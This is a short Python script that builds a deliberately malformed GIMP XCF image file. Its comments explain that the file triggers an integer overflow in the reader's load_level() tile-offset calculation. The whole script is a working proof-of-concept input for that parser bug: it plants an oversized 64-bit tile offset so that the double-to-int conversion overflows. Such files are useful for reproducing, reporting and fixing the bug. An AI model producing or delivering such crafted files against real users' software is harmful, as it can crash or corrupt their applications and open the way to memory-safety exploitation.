#!/usr/bin/env python3
import struct
import sys
from pathlib import Path


def u32(value):
    return struct.pack(">I", value)


def u64(value):
    return struct.pack(">Q", value)


def patch_u64(buf, pos, value):
    buf[pos:pos + 8] = u64(value)


def main():
    if len(sys.argv) != 2:
        raise SystemExit(f"usage: {sys.argv[0]} OUTPUT.xcf")

    out = Path(sys.argv[1])
    data = bytearray()

    # XCF v004 uses 64-bit offsets in this reader. Precision 150 is accepted.
    data += b"gimp xcf v004\x00"
    data += u32(1) + u32(1) + u32(0) + u32(150)
    data += u32(0) + u32(0)

    layer_offset_pos = len(data)
    data += u64(0) + u64(0)

    layer_offset = len(data)
    patch_u64(data, layer_offset_pos, layer_offset)
    data += u32(1) + u32(1) + u32(0)
    data += u32(1) + b"\x00"
    data += u32(0) + u32(0)

    hierarchy_offset_pos = len(data)
    data += u64(0) + u64(0)

    hierarchy_offset = len(data)
    patch_u64(data, hierarchy_offset_pos, hierarchy_offset)
    data += u32(1) + u32(1) + u32(4)

    level_offset_pos = len(data)
    data += u64(0)
    data += u32(0)

    level_offset = len(data)
    patch_u64(data, level_offset_pos, level_offset)
    data += u32(1) + u32(1)

    # load_level() treats a zero next-tile offset as offset + 64*64*4*1.5.
    # This positive int64 value overflows when converted back from double.
    data += u64(0x7FFFFFFFFFFFF000)
    data += u64(0)

    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_bytes(data)


if __name__ == "__main__":
    main()
